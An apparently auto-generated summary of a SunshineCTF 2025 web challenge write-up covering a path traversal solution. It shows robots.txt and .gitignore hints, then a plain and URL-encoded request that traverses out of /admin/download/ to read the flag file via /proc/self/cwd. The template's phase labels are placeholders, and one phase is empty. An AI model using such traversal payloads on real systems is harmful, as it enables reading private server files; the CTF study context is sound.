# Lunar Code Invasion 2025

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8C270B27B676A8AB`
> Repository: SunshineCTF/SunshineCTF-2025-Public
> Original path: Web/Lunar_File_Invasion/writeup.md
> Source: https://github.com/SunshineCTF/SunshineCTF-2025-Public/blob/2298771a7313a38d5bfbdca94f558b75b9eaf1ac/Web/Lunar_File_Invasion/writeup.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** SunshineCTF 2025 Public
**Difficulty:** 

## Description

Public sunshinectf 2025 public write-up for Lunar Code Invasion 2025.

## Concept

Public sunshinectf 2025 public write-up for Lunar Code Invasion 2025.

## Objective

Reproduce the documented solution for Lunar Code Invasion 2025 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, file, git

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
# don't need web scrapers scraping these sensitive files:

Disallow: /.gitignore_test
Disallow: /login
Disallow: /admin/dashboard
Disallow: /2FA

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
# this tells the git CLI to ignore these files so they're not pushed to the repos by mistake.
# this is because Muhammad noticed there were temporary files being stored on the disk when being edited
# something about EMACs.

# From MUHAMMAD: please make sure to name this .gitignore or it will not work !!!!

# static files are stored in the /static directory.
/index/static/login.html~
/index/static/index.html~
/index/static/error.html~

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```python
...

with open("./FLAG/flag.txt", 'r') as f:
    FLAG = f.read()

...
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
GET /admin/download/.././.././.././.././.././.././.././.././.././.././.././.././.././.././.././.././.././.././.././.././proc/self/cwd/FLAG/flag.txt

URLEncoded:

GET /admin/download/%2e%2e%2f%2e%2f%2e%2e%2f%2e%2f%2e%2e%2f%2e%2f%2e%2e%2f%2e%2f%2e%2e%2f%2e%2f%2e%2e%2f%2e%2f%2e%2e%2f%2e%2f%2e%2e%2f%2e%2f%2e%2e%2f%2e%2f%2e%2e%2f%2e%2f%2e%2e%2f%2e%2f%2e%2e%2f%2e%2f%2e%2e%2f%2e%2f%2e%2e%2f%2e%2f%2e%2e%2f%2e%2f%2e%2e%2f%2e%2f%2e%2e%2f%2e%2f%2e%2e%2f%2e%2f%2e%2e%2f%2e%2f%2e%2e%2f%2e%2f%70%72%6f%63%2f%73%65%6c%66%2f%63%77%64%2f%46%4c%41%47%2f%66%6c%61%67%2e%74%78%74

## Source

- Repository: `SunshineCTF/SunshineCTF-2025-Public`
- Path: `Web/Lunar_File_Invasion/writeup.md`
- Commit: `2298771a7313a38d5bfbdca94f558b75b9eaf1ac`
- URL: https://github.com/SunshineCTF/SunshineCTF-2025-Public/blob/2298771a7313a38d5bfbdca94f558b75b9eaf1ac/Web/Lunar_File_Invasion/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
